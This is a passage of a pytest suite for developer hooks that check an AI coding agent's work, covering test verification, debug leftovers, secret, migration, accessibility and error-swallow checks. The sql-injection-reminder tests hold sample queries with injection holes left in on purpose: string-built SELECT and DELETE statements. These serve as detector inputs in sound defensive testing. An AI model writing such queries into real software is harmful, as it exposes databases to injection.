    _verify_work_py_repo(tmp_path)  # untracked (i.e. changed) failing test_x.py
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_VERIFY_TESTS="changed")
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_blocked(r)
    assert_json_with(r.stdout, "Verification failed")


@requires_python3
def test_verify_work_changed_mode_skips_unchanged_tests(tmp_path):
    # changed mode: a COMMITTED failing test is not re-run when only an unrelated source file
    # changed and nothing maps to it — the whole point of `changed`.
    run = init_git_repo(tmp_path)
    (tmp_path / "pyproject.toml").write_text('[project]\nname = "x"\n')
    (tmp_path / "test_x.py").write_text("def test_bad():\n    assert 7 == 42\n")
    run("add", "-A")
    run("commit", "-q", "-m", "init")
    (tmp_path / "src.py").write_text("x = 1\n")  # unrelated change, no mapped test
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_VERIFY_TESTS="changed")
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_verify_work_changed_mode_maps_source_to_minitest(tmp_path):
    # changed mode maps a modified source file to its Rails test path
    # (app/models/user.rb → test/models/user_test.rb) and runs only that.
    run = init_git_repo(tmp_path)
    (tmp_path / "Gemfile").write_text("gem 'minitest'\n")
    (tmp_path / "bin").mkdir()
    # Fake bin/rails: on `test`, echo the file args it received, then fail so it surfaces.
    rails = tmp_path / "bin" / "rails"
    rails.write_text(
        '#!/bin/bash\nif [ "$1" = test ]; then shift; echo "RAILS-TEST-ARGS: $*"; exit 1; fi\n'
    )
    rails.chmod(0o755)
    (tmp_path / "app" / "models").mkdir(parents=True)
    (tmp_path / "app" / "models" / "user.rb").write_text("class User\nend\n")
    (tmp_path / "test" / "models").mkdir(parents=True)
    (tmp_path / "test" / "models" / "user_test.rb").write_text("# test\n")
    run("add", "-A")
    run("commit", "-q", "-m", "init")
    (tmp_path / "app" / "models" / "user.rb").write_text("class User\n  V = 1\nend\n")
    env = base_env(
        TMPDIR=str(tmp_path),
        DEV_HOOKS_VERIFY_TESTS="changed",
    )
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_blocked(r)
    body = json.dumps(assert_json_with(r.stdout, "Verification failed"))
    assert "RAILS-TEST-ARGS: test/models/user_test.rb" in body


@requires_python3
@requires_timeout
def test_verify_work_slow_suite_recommends_changed(tmp_path):
    # A test run that exceeds the soft timeout is stopped gracefully (exit 124 internally) and
    # the hook recommends `changed` mode / smoke tests instead of being hard-killed silently.
    init_git_repo(tmp_path)
    (tmp_path / "pyproject.toml").write_text('[project]\nname = "x"\n')
    (tmp_path / "test_slow.py").write_text(
        "import time\n\n\ndef test_slow():\n    time.sleep(5)\n"
    )
    env = base_env(
        TMPDIR=str(tmp_path),
        DEV_HOOKS_VERIFY_TEST_TIMEOUT="1",
    )
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_blocked(r)
    body = json.dumps(assert_json_with(r.stdout, "too slow"))
    assert "DEV_HOOKS_VERIFY_TESTS=changed" in body
    assert "smoke-test" in body


SLOW = "sleep 5\n"
SLOW_LINTERS = {
    # name: (files to write, fake tool on PATH, its body)
    "ruff": ({"ruff.toml": "", "mod.py": "x = 1\n"}, "ruff", SLOW),
    "rubocop": (
        {".rubocop.yml": "", "x.rb": "x = 1\n"},
        "bundle",
        'if [ "$1" = list ]; then echo "  * rubocop (1.0)"; exit 0; fi\n' + SLOW,
    ),
}


@pytest.mark.parametrize("linter", SLOW_LINTERS)
def test_verify_work_caps_a_slow_linter(tmp_path, linter):
    # A linter that runs past the soft cap is stopped like a slow suite, not left to the
    # 120 s hard kill; with no verdict it is named in an advisory, never reported as failing.
    files, tool, body = SLOW_LINTERS[linter]
    init_git_repo(tmp_path)
    for name, text in files.items():
        (tmp_path / name).write_text(text)
    bindir = tmp_path / "bin"
    bindir.mkdir()
    (bindir / tool).write_text("#!/bin/bash\n" + body)
    (bindir / tool).chmod(0o755)
    env = base_env(
        PATH=f"{bindir}:{os.environ['PATH']}",
        DEV_HOOKS_VERIFY_TEST_TIMEOUT="1",
        DEV_HOOKS_VERIFY_TESTS="off",
    )
    started = time.monotonic()
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert time.monotonic() - started < 4
    assert stop_blocked(r)
    body = json.dumps(assert_json_with(r.stdout, "result is unknown"))
    assert "Verification failed" not in body


def test_verify_work_changed_mode_maps_lib_to_flat_gem_spec(tmp_path):
    # changed mode: a conventional (non-Rails) gem keeps lib/foo.rb's spec at spec/foo_spec.rb,
    # NOT spec/lib/. The mapping must offer the flat candidate too, or it silently runs nothing.
    run = init_git_repo(tmp_path)
    (tmp_path / ".rspec").write_text("--require spec_helper\n")
    (tmp_path / "lib").mkdir()
    (tmp_path / "lib" / "foo.rb").write_text("module Foo\nend\n")
    (tmp_path / "spec").mkdir()
    (tmp_path / "spec" / "foo_spec.rb").write_text("# spec\n")
    # Fake `bundle`: on `exec rspec`, echo the file args and fail so the run surfaces.
    bindir = _fake_bundle(
        tmp_path,
        'if [ "$1" = exec ] && [ "$2" = rspec ]; then shift 2; echo "RSPEC-ARGS: $*"; exit 1; fi\nexit 0\n',
    )
    run("add", "-A")
    run("commit", "-q", "-m", "init")
    (tmp_path / "lib" / "foo.rb").write_text("module Foo\n  V = 1\nend\n")
    env = base_env(
        PATH=f"{bindir}:{os.environ['PATH']}",
        TMPDIR=str(tmp_path),
        DEV_HOOKS_VERIFY_TESTS="changed",
    )
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_blocked(r)
    body = json.dumps(assert_json_with(r.stdout, "Verification failed"))
    assert "RSPEC-ARGS: spec/foo_spec.rb" in body


@requires_python3
def test_verify_work_non_numeric_timeout_falls_back(tmp_path):
    # A typo'd DEV_HOOKS_VERIFY_TEST_TIMEOUT must not make `timeout` error the run out (exit 125)
    # and get misreported as a test failure — it falls back to the default and tests run normally.
    _verify_work_py_repo(tmp_path)  # untracked, failing test_x.py
    env = base_env(
        TMPDIR=str(tmp_path),
        DEV_HOOKS_VERIFY_TEST_TIMEOUT="abc",
    )
    r = run_hook("verify-work.sh", cwd=tmp_path, env=env)
    assert stop_blocked(r)
    body = json.dumps(assert_json_with(r.stdout, "Verification failed"))
    assert (
        "pytest" in body
    )  # the real pytest failure surfaced, not a `timeout` usage error
    assert "too slow" not in body


# ── debug-leftover-reminder.sh ──────────────────────────────────────────────────────
DEBUG_SENTINEL = "[debug-leftover] new debug statements detected this session"


def test_debug_leftover_fires_on_new_debug_lines(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "foo.py").write_text("def f():\n    breakpoint()\n    return 1\n")
    (tmp_path / "bar.rb").write_text("def g\n  p x\nend\n")  # untracked code
    r = run_hook(
        "debug-leftover-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
    )
    assert stop_blocked(r)
    payload = assert_json_with(r.stdout, "[debug-leftover]")
    body = json.dumps(payload)
    assert "foo.py" in body and "bar.rb" in body


def test_debug_leftover_silent_for_preexisting_committed(tmp_path):
    run = init_git_repo(tmp_path)
    (tmp_path / "foo.py").write_text("def f():\n    breakpoint()\n")
    run("add", "foo.py")
    run("commit", "-q", "-m", "add foo")
    # No new changes → the committed breakpoint() is pre-existing and ignored.
    r = run_hook(
        "debug-leftover-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_debug_leftover_ignores_test_files(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "test_foo.py").write_text("breakpoint()\n")  # a test file
    r = run_hook(
        "debug-leftover-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


# ── secret-plaintext-reminder.sh ────────────────────────────────────────────────────
def test_secret_plaintext_silent_for_env_reference(tmp_path):
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_SECRETS=None)
    payload = json.dumps(
        {
            "tool_input": {
                "file_path": str(tmp_path / "config.js"),
                "content": "const API_KEY = process.env.API_KEY;\n",
            },
            "session_id": "s2",
        }
    )
    r = run_hook("secret-plaintext-reminder.sh", stdin=payload, env=env)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_secret_plaintext_silent_for_placeholder(tmp_path):
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_SECRETS=None)
    payload = json.dumps(
        {
            "tool_input": {
                "file_path": str(tmp_path / ".env"),
                "content": 'API_KEY="your-key-here"\n',
            },
            "session_id": "s3",
        }
    )
    r = run_hook("secret-plaintext-reminder.sh", stdin=payload, env=env)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_secret_plaintext_silent_for_example_file(tmp_path):
    env = base_env(TMPDIR=str(tmp_path), DEV_HOOKS_SECRETS=None)
    payload = json.dumps(
        {
            "tool_input": {
                "file_path": str(tmp_path / ".env.example"),
                "content": 'API_KEY="testtesttest"\n',  # deliberately low-entropy fake
            },
            "session_id": "s4",
        }
    )
    r = run_hook("secret-plaintext-reminder.sh", stdin=payload, env=env)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_secret_plaintext_fires_on_multiedit_payload(tmp_path):
    # MultiEdit's edits[].new_string flows through the shared reminder_content extraction.
    payload = json.dumps(
        {
            "tool_name": "MultiEdit",
            "tool_input": {
                "file_path": str(tmp_path / "settings.py"),
                "edits": [
                    {"old_string": "x = 1", "new_string": 'API_KEY="testtesttest"\n'}
                ],
            },
            "session_id": "s6",
        }
    )
    r = run_hook(
        "secret-plaintext-reminder.sh",
        stdin=payload,
        env=base_env(TMPDIR=str(tmp_path), DEV_HOOKS_SECRETS=None),
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "env-to-fnox")


# ── missing-test-reminder.sh ────────────────────────────────────────────────────────
MISSING_TEST_SENTINEL = "[missing-test] new source files without tests this session"


def test_missing_test_fires_for_untested_new_file(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "foo.py").write_text("def f():\n    return 1\n")  # new, no test
    r = run_hook(
        "missing-test-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
    )
    assert stop_blocked(r)
    assert_json_with(r.stdout, "[missing-test]")


def test_missing_test_fires_for_a_new_file_whose_name_has_a_space(tmp_path):
    # Porcelain v1 quotes such a path; read with its quotes it never existed on disk.
    run = init_git_repo(tmp_path)
    (tmp_path / "my module.py").write_text("def f():\n    return 1\n")
    run("add", "my module.py")
    r = run_hook(
        "missing-test-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
    )
    assert stop_blocked(r)
    assert_json_with(r.stdout, "my module.py")


def test_missing_test_silent_when_test_present(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "foo.py").write_text("def f():\n    return 1\n")
    (tmp_path / "test_foo.py").write_text("def test_f():\n    assert True\n")
    r = run_hook(
        "missing-test-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


@pytest.mark.parametrize("path", ["vendor/lib.js", "dist/bundle.js", "build/out.js"])
def test_missing_test_silent_for_vendored_dirs(tmp_path, path):
    # No .jscpd.json in the repo -> the hook's built-in DEFAULT_VENDOR_DIRS fallback applies.
    # Stage the file so porcelain lists the individual path (git collapses *brand-new*
    # untracked dirs to "vendor/", which would skip via the not-a-source-ext path instead and
    # not exercise is_vendored's dir matching).
    run = init_git_repo(tmp_path)
    f = tmp_path / path
    f.parent.mkdir(parents=True, exist_ok=True)
    f.write_text("export const x = 1\n")
    run("add", path)
    r = run_hook(
        "missing-test-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_missing_test_silent_for_minified_file(tmp_path):
    init_git_repo(tmp_path)
    (tmp_path / "app.min.js").write_text(
        "var x=1\n"
    )  # minified, hand-written test pointless
    r = run_hook(
        "missing-test-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


@pytest.mark.parametrize("jscpd_key", ["ignore", "ignorePattern"])
def test_missing_test_reads_jscpd_ignore_at_runtime(tmp_path, jscpd_key):
    # The repo's own .jscpd.json drives the skip list: a dir it ignores is skipped, but a
    # plain source file still fires (so the gate didn't over-broaden). Stage both files so the
    # vendored path is listed individually (see note in the vendored-dirs test). `ignore` is
    # the v12+ key (the one jscpd v5 honors for paths); `ignorePattern` is the pre-v12 key,
    # still honored so not-yet-upgraded repos keep their exclusions.
    run = init_git_repo(tmp_path)
    (tmp_path / ".jscpd.json").write_text(json.dumps({jscpd_key: ["**/thirdparty/**"]}))
    (tmp_path / "thirdparty").mkdir()
    (tmp_path / "thirdparty" / "x.js").write_text("export const x = 1\n")
    (tmp_path / "bar.py").write_text("def f():\n    return 1\n")
    run("add", "thirdparty/x.js", "bar.py")
    r = run_hook(
        "missing-test-reminder.sh",
        cwd=tmp_path,
        stdin=_own_payload(tmp_path),
    )
    assert stop_blocked(r)
    assert "bar.py" in r.stdout
    assert "thirdparty" not in r.stdout


def test_missing_test_fires_for_file_added_in_session_commit(tmp_path):
    # The commit-as-you-go blind spot: CLAUDE.md mandates incremental commits, so a new
    # source file is almost always committed before Stop fires and porcelain status alone
    # sees nothing. Commits made since the session started must still count.
    run = init_git_repo(tmp_path)
    (tmp_path / "seed.txt").write_text("x\n")
    _commit_dated(tmp_path, run, "2000-01-01T00:00:00", msg="init")
    (tmp_path / "widget.py").write_text("def f():\n    return 1\n")
    _commit_dated(tmp_path, run, "2020-01-01T00:00:00", msg="add widget")
    r = run_hook(
        "missing-test-reminder.sh",
        cwd=tmp_path,
        stdin=_stop_payload(tmp_path, started="2010-01-01T00:00:00.000Z"),
    )
    assert stop_blocked(r)
    assert "widget.py" in r.stdout


def test_missing_test_silent_for_file_committed_before_session(tmp_path):
    # Pre-existing repo files are not this session's work — never nag about them.
    run = init_git_repo(tmp_path)
    (tmp_path / "legacy.py").write_text("def f():\n    return 1\n")
    _commit_dated(tmp_path, run, "2000-01-01T00:00:00", msg="legacy")
    r = run_hook(
        "missing-test-reminder.sh",
        cwd=tmp_path,
        stdin=_stop_payload(tmp_path, started="2010-01-01T00:00:00.000Z"),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_missing_test_silent_when_session_commit_added_its_test(tmp_path):
    run = init_git_repo(tmp_path)
    (tmp_path / "seed.txt").write_text("x\n")
    _commit_dated(tmp_path, run, "2000-01-01T00:00:00", msg="init")
    (tmp_path / "widget.py").write_text("def f():\n    return 1\n")
    (tmp_path / "test_widget.py").write_text("def test_f():\n    assert True\n")
    _commit_dated(tmp_path, run, "2020-01-01T00:00:00", msg="add widget + test")
    r = run_hook(
        "missing-test-reminder.sh",
        cwd=tmp_path,
        stdin=_stop_payload(tmp_path, started="2010-01-01T00:00:00.000Z"),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


def test_missing_test_silent_for_session_file_added_then_deleted(tmp_path):
    # Added and removed again within the session: nothing left to test.
    run = init_git_repo(tmp_path)
    (tmp_path / "seed.txt").write_text("x\n")
    _commit_dated(tmp_path, run, "2000-01-01T00:00:00", msg="init")
    scratch = tmp_path / "scratch.py"
    scratch.write_text("def f():\n    return 1\n")
    _commit_dated(tmp_path, run, "2020-01-01T00:00:00", msg="add scratch")
    scratch.unlink()
    _commit_dated(tmp_path, run, "2020-01-02T00:00:00", msg="drop scratch")
    r = run_hook(
        "missing-test-reminder.sh",
        cwd=tmp_path,
        stdin=_stop_payload(tmp_path, started="2010-01-01T00:00:00.000Z"),
    )
    assert stop_allowed(r)
    assert r.stdout.strip() == ""


# ── ci-action-ref-reminder.sh (reminder-only; never hits the network) ────────────────
def _workflow(tmp_path, name="ci.yml", body="      - uses: astral-sh/setup-uv@v8\n"):
    wf = tmp_path / name
    wf.write_text("jobs:\n  x:\n    steps:\n" + body)
    return wf


def test_ci_action_ref_fires_for_workflow(tmp_path):
    wf = _workflow(tmp_path)
    payload = json.dumps({"tool_input": {"file_path": str(wf)}, "session_id": "c1"})
    r = run_hook(
        "ci-action-ref-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    # Points Claude at the bundled checker, not a network call by the hook itself.
    assert_json_with(r.stdout, "check_action_refs.sh")


def test_ci_action_ref_silent_for_yaml_without_uses(tmp_path):
    plain = tmp_path / "config.yml"
    plain.write_text("a: 1\nb: 2\n")
    payload = json.dumps({"tool_input": {"file_path": str(plain)}, "session_id": "c2"})
    r = run_hook(
        "ci-action-ref-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_ci_action_ref_silent_for_non_yaml(tmp_path):
    other = tmp_path / "notes.txt"
    other.write_text("uses: astral-sh/setup-uv@v8\n")  # not a .yml/.yaml file
    payload = json.dumps({"tool_input": {"file_path": str(other)}, "session_id": "c3"})
    r = run_hook(
        "ci-action-ref-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── migration-safety-reminder.sh ────────────────────────────────────────────────────
def _migration_run(tmp_path, rel, session="g1"):
    f = tmp_path / rel
    f.parent.mkdir(parents=True, exist_ok=True)
    f.write_text("# migration\n")
    payload = json.dumps({"tool_input": {"file_path": str(f)}, "session_id": session})
    return run_hook(
        "migration-safety-reminder.sh",
        stdin=payload,
        env=base_env(TMPDIR=str(tmp_path)),
    )


def test_migration_fires_for_rails(tmp_path):
    r = _migration_run(tmp_path, "db/migrate/20240101_add_users.rb")
    assert r.returncode == 0
    assert_json_with(r.stdout, "concurrently")


def test_migration_fires_for_django(tmp_path):
    r = _migration_run(tmp_path, "app/migrations/0002_add_field.py", session="g2")
    assert r.returncode == 0
    assert_json_with(r.stdout, "Reversible")


def test_migration_fires_for_alembic_versions(tmp_path):
    r = _migration_run(tmp_path, "alembic/versions/abc123_init.py", session="g3")
    assert r.returncode == 0
    assert_json_with(r.stdout, "migration")


def test_migration_silent_for_migrations_init(tmp_path):
    r = _migration_run(tmp_path, "app/migrations/__init__.py", session="g4")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_migration_silent_for_ordinary_model(tmp_path):
    r = _migration_run(tmp_path, "app/models/user.rb", session="g5")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── migration-safety-reminder.sh prompt (UserPromptSubmit) ──────────────────────────
def _migration_prompt_run(tmp_path, prompt, session="mp", **env):
    payload = {"prompt": prompt, "cwd": "/x/y", "session_id": session}
    return run_hook(
        "migration-safety-reminder.sh",
        args=("prompt",),
        stdin=json.dumps(payload),
        env=base_env(TMPDIR=str(tmp_path), DEV_HOOKS_FIRE_LOG=None, **env),
    )


@pytest.mark.parametrize(
    "prompt",
    [
        "Add a nullable archived_at column to the searches table",
        'Add a "status" column to the users table',
        "add `archived_at` column to searches",
        "add an archived_at:datetime column to searches",
        "add a page_count column to books",
        "rename the airtable_id column to external_id",
        "make the name column not null",
        "change the type of the price column",
        "create a users table",
        "create table audit_logs with actor and action",
        "can you write a Prisma migration for the new feedback model?",
        "We need a database migration that splits name into first and last",
        "write a migration that drops the legacy_id column",
        "migrate the database to add archived_at",
        "Drop the old index on candidates and rename the table",
        "Backfill the hired_at column for every existing placement",
        "this needs a schema change: status becomes an enum",
        "please ALTER TABLE jobs so owner_id is not null",
    ],
)
def test_migration_prompt_fires_on_a_typed_schema_change(tmp_path, prompt):
    r = _migration_prompt_run(tmp_path, prompt)
    assert r.returncode == 0
    out = assert_json_with(r.stdout, "before you write code")
    assert out["hookSpecificOutput"]["hookEventName"] == "UserPromptSubmit"
    assert "Reversible" in r.stdout


@pytest.mark.parametrize(
    "prompt",
    [
        # "migration" alone is a project name in some repos, not a schema change.
        "What is left on the Artemis to Minerva migration this week?",
        "Add a column to the comparison table in the README",
        "add an index page for the docs",
        "remove the table of contents from the report",
        "Can you rename the Stop hook and update its tests?",
        "write the migration status update for the team",
        "add tests for the table component",
        "rename the table header in the React component",
        "add a column to the kanban board",
        "Add the candidates table to the sidebar nav",
        "make a table of the results per year",
        "create index.ts",
        "add an index signature to this type",
        "add a constraint to the layout",
        "backfill the missing tests",
        "Update the JSON schema change log",
        "schema migration for zod",
        "<task-notification>\n<summary>add a column to the users table</summary>\n</task-notification>",
        'review this: <pasted_content id="p1">ALTER TABLE jobs ADD COLUMN x</pasted_content id="p1">',
    ],
)
def test_migration_prompt_silent_without_a_typed_schema_change(tmp_path, prompt):
    r = _migration_prompt_run(tmp_path, prompt)
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_migration_prompt_fires_once_and_leaves_the_write_check_armed(tmp_path):
    prompt = "Add a nullable archived_at column to the searches table"
    assert _migration_prompt_run(tmp_path, prompt, session="g6").stdout.strip() != ""
    assert _migration_prompt_run(tmp_path, prompt, session="g6").stdout.strip() == ""
    # The after-write check is the safety net: the prompt-time fire must not use it up.
    r = _migration_run(tmp_path, "db/migrate/20240101_add_users.rb", session="g6")
    assert_json_with(r.stdout, "You just wrote a database migration")


def test_migration_prompt_silent_when_opted_out(tmp_path):
    r = _migration_prompt_run(
        tmp_path, "Backfill the hired_at column", DEV_HOOKS_MIGRATION="false"
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── a11y-reminder.sh ─────────────────────────────────────────────────────────────────
def _a11y_run(tmp_path, name, content, session="h1"):
    f = tmp_path / name
    f.write_text(content)
    payload = json.dumps(
        {"tool_input": {"file_path": str(f), "content": content}, "session_id": session}
    )
    return run_hook(
        "a11y-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )


def test_a11y_fires_for_img_without_alt(tmp_path):
    r = _a11y_run(tmp_path, "v.html", "<img src='logo.png'>\n")
    assert r.returncode == 0
    assert_json_with(r.stdout, "no alt attribute")


def test_a11y_fires_for_icon_only_button(tmp_path):
    r = _a11y_run(
        tmp_path, "b.html", "<button><svg viewBox='0 0 1 1'></svg></button>\n", "h2"
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "icon-only")


def test_a11y_fires_for_click_on_div(tmp_path):
    r = _a11y_run(tmp_path, "c.jsx", "<div onClick={save}>Save</div>\n", "h3")
    assert r.returncode == 0
    assert_json_with(r.stdout, "non-interactive")


def test_a11y_silent_for_accessible_markup(tmp_path):
    content = '<img src="logo.png" alt="Logo">\n<button>Save</button>\n'
    r = _a11y_run(tmp_path, "ok.html", content, "h4")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_a11y_silent_for_non_frontend_file(tmp_path):
    r = _a11y_run(tmp_path, "notes.py", "img = '<img>'  # not markup\n", "h5")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── sql-injection-reminder.sh ────────────────────────────────────────────────────────
def _sql_run(tmp_path, name, content, session="i1"):
    payload = json.dumps(
        {
            "tool_input": {"file_path": str(tmp_path / name), "content": content},
            "session_id": session,
        }
    )
    return run_hook(
        "sql-injection-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )


def test_sql_fires_for_python_fstring(tmp_path):
    r = _sql_run(tmp_path, "q.py", 'cur.execute(f"SELECT * FROM t WHERE id = {uid}")\n')
    assert r.returncode == 0
    assert_json_with(r.stdout, "parameterized")


def test_sql_fires_for_ruby_interpolation(tmp_path):
    r = _sql_run(
        tmp_path,
        "q.rb",
        'User.find_by_sql("SELECT * FROM users WHERE id = #{id}")\n',
        "i2",
    )
    assert r.returncode == 0
    assert_json_with(r.stdout, "parameterized")


def test_sql_fires_for_concatenation(tmp_path):
    r = _sql_run(tmp_path, "q.js", 'db.query("DELETE FROM t WHERE id = " + id)\n', "i3")
    assert r.returncode == 0
    assert_json_with(r.stdout, "parameterized")


def test_sql_silent_for_parameterized(tmp_path):
    r = _sql_run(
        tmp_path,
        "ok.py",
        'cur.execute("SELECT * FROM t WHERE id = %s", (uid,))\n',
        "i4",
    )
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_sql_silent_for_non_sql_fstring(tmp_path):
    r = _sql_run(tmp_path, "ok.py", 'msg = f"hello {name}, welcome back"\n', "i5")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── error-swallow-reminder.sh ────────────────────────────────────────────────────────
def _swallow_run(tmp_path, name, content, session="j1"):
    payload = json.dumps(
        {
            "tool_input": {"file_path": str(tmp_path / name), "content": content},
            "session_id": session,
        }
    )
    return run_hook(
        "error-swallow-reminder.sh", stdin=payload, env=base_env(TMPDIR=str(tmp_path))
    )


def test_swallow_fires_for_bare_except(tmp_path):
    r = _swallow_run(tmp_path, "e.py", "try:\n    f()\nexcept:\n    pass\n")
    assert r.returncode == 0
    assert_json_with(r.stdout, "bare `except:`")


@pytest.mark.parametrize(
    "handler",
    [
        "except Exception:\n    pass",
        "except BaseException as e:\n    pass",
        "except (Exception):\n    pass",
        "except (Exception, ValueError):\n    pass",
        "except (ValueError, Exception):  # why\n    pass",
        "except Exception: pass",
        "except Exception:\n    ...",
        "except* Exception:\n    pass",
    ],
)
def test_swallow_fires_for_broad_except_pass(tmp_path, handler):
    r = _swallow_run(tmp_path, "e.py", f"try:\n    f()\n{handler}\n", "j2")
    assert r.returncode == 0
    assert_json_with(r.stdout, "swallows")


@pytest.mark.parametrize(
    "handler",
    [
        # Catching the exact exception you expect is what the nudge itself asks for.
        "except ValueError:\n    pass",
        "except (IsADirectoryError, FileNotFoundError):\n    pass",
        "except MyException:\n    pass",
        # A deliberate catch-all, marked as one.
        "except Exception:  # noqa: BLE001 - best effort\n    pass",
    ],
)
def test_swallow_silent_for_narrow_or_marked_except_pass(tmp_path, handler):
    r = _swallow_run(tmp_path, "e.py", f"try:\n    f()\n{handler}\n", "j6")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_swallow_silent_for_prose(tmp_path):
    # A review or README that quotes `catch {}` is not code.
    r = _swallow_run(tmp_path, "notes.md", "It fired on `catch {}` in prose.\n", "j7")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


def test_swallow_fires_for_empty_js_catch(tmp_path):
    r = _swallow_run(tmp_path, "e.js", "try { f() } catch (e) {}\n", "j3")
    assert r.returncode == 0
    assert_json_with(r.stdout, "catch")


def test_swallow_fires_for_empty_ruby_rescue(tmp_path):
    r = _swallow_run(tmp_path, "e.rb", "begin\n  f\nrescue => e\nend\n", "j4")
    assert r.returncode == 0
    assert_json_with(r.stdout, "rescue")


def test_swallow_silent_for_handled(tmp_path):
    content = "try:\n    f()\nexcept ValueError as e:\n    log(e)\n    raise\n"
    r = _swallow_run(tmp_path, "ok.py", content, "j5")
    assert r.returncode == 0
    assert r.stdout.strip() == ""


# ── cross-hook behavior: opt-out and fire-once-per-session ──────────────────────────
# Every reminder hook honors its DEV_HOOKS_* opt-out env var, and the marker-based hooks
# fire at most once per session (per category/file where applicable). One payload table
# drives both checks; each builder returns a payload that would otherwise make its hook
# fire. dockerfile-reminder is opt-out-only: with hadolint installed it deliberately
# lints on EVERY write, so it has no fire-once guarantee to pin.


def _latest_deps_payload(tmp_path):
    return json.dumps(
        {
            "tool_input": {"file_path": str(tmp_path / "pyproject.toml")},
            "session_id": "x1",
        }
    )


def _dockerfile_payload(tmp_path):
    f = tmp_path / "Dockerfile"
    f.write_text("FROM alpine:3.20\nRUN echo hi\n")
    return json.dumps({"tool_input": {"file_path": str(f)}, "session_id": "x1"})


def _popover_payload(tmp_path):
    f = tmp_path / "tooltip_controller.js"
    f.write_text("// tip\n")
    return json.dumps({"tool_input": {"file_path": str(f)}, "session_id": "x1"})


def _secret_payload(tmp_path):
    return json.dumps(
        {
            "tool_input": {
                "file_path": str(tmp_path / ".env"),
                "content": 'API_KEY="testtesttest"\n',  # deliberately low-entropy fake
            },
            "session_id": "x1",
        }
    )


def _ci_action_payload(tmp_path):
    return json.dumps(
        {"tool_input": {"file_path": str(_workflow(tmp_path))}, "session_id": "x1"}
    )


def _migration_payload(tmp_path):
    return json.dumps(
        {
            "tool_input": {"file_path": str(tmp_path / "db" / "migrate" / "001_x.rb")},
            "session_id": "x1",
        }
    )


def _a11y_payload(tmp_path):
    return json.dumps(
        {
            "tool_input": {
                "file_path": str(tmp_path / "view.html"),
                "content": "<img src='logo.png'>\n",
            },
            "session_id": "x1",
        }
    )


def _sql_injection_payload(tmp_path):
    return json.dumps(
        {
            "tool_input": {
                "file_path": str(tmp_path / "q.py"),
                "content": 'q = f"SELECT * FROM users WHERE id = {uid}"\n',
            },
            "session_id": "x1",
        }
    )


def _error_swallow_payload(tmp_path):
    return json.dumps(
        {
            "tool_input": {
                "file_path": str(tmp_path / "e.py"),
                "content": "try:\n    f()\nexcept:\n    pass\n",
            },
            "session_id": "x1",
        }
    )


# (script, opt-out env var, payload builder, needle expected in the firing output)
FIRE_ONCE_REMINDERS = [
    ("latest-deps-reminder.sh", "DEV_HOOKS_LATEST_DEPS", _latest_deps_payload, "stale"),
    ("scaffold-reminder.sh", "DEV_HOOKS_SCAFFOLD", _scaffold_payload, "rails new"),
    (
        "popover-reminder.sh",
        "DEV_HOOKS_POPOVER",
        _popover_payload,
        "popovers-tooltips",
    ),
    (
        "secret-plaintext-reminder.sh",
        "DEV_HOOKS_SECRETS",
        _secret_payload,
        "env-to-fnox",
    ),
    (
        "ci-action-ref-reminder.sh",
        "DEV_HOOKS_CI_ACTION_REFS",
        _ci_action_payload,
        "check_action_refs.sh",
    ),
    (
        "migration-safety-reminder.sh",
        "DEV_HOOKS_MIGRATION",
        _migration_payload,
        "migration",
    ),
